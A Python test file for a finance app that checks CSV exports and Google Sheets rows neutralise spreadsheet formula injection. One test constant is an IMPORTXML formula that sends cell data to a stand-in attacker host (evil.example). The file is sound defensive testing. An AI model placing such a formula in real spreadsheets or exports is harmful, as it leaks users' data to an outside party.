"""Exported text must never be evaluated as a spreadsheet formula."""

from __future__ import annotations

import csv
import io
from unittest.mock import MagicMock

import pytest

from spectra.ai import CategorisedTransaction
from spectra.sheets import SheetsClient
from spectra.spreadsheet import spreadsheet_safe
from spectra.web.server import _transactions_to_csv

FORMULA = '=IMPORTXML("https://evil.example/?"&A1,"//a")'


@pytest.mark.parametrize(
    "value", [FORMULA, "+1+1", "-2+3", "@SUM(A1)", "\t=1", "\r=1", "  =1+1", "-A1", "+39 02 1234"],
)
def test_formula_like_text_is_neutralized(value: str) -> None:
    assert spreadsheet_safe(value) == f"'{value}"


@pytest.mark.parametrize(
    "value", ["Esselunga", "", "-12.50", "+3,20", "-7", -12.5, 0, None, "A=B", "2026-02-22"],
)
def test_ordinary_values_are_unchanged(value) -> None:
    assert spreadsheet_safe(value) == value


def test_csv_export_neutralizes_text_and_keeps_amounts() -> None:
    exported = _transactions_to_csv([{
        "id": "1", "merchant": FORMULA, "category": "@cat", "amount": -4.5,
        "amount_decimal": "-4.50", "original_description": "+cmd",
    }])
    row = next(csv.DictReader(io.StringIO(exported)))
    assert row["merchant"] == f"'{FORMULA}"
    assert row["category"] == "'@cat"
    assert row["original_description"] == "'+cmd"
    assert (row["amount"], row["amount_decimal"]) == ("-4.5", "-4.50")


def test_google_sheets_rows_neutralize_text() -> None:
    client = SheetsClient.__new__(SheetsClient)
    worksheet = MagicMock()
    client._get_or_create_year_sheet = MagicMock(return_value=worksheet)
    client._ensure_header_on = MagicMock()
    client._auto_resize = MagicMock()
    client.append_transactions([CategorisedTransaction(
        id="1", original_description=FORMULA, clean_name=FORMULA, category="=1",
        amount=-4.5, currency="EUR", date="2026-02-22",
    )])
    row = worksheet.append_rows.call_args.args[0][0]
    assert row[:5] == ["2026-02-22", f"'{FORMULA}", f"'{FORMULA}", "'=1", -4.5]
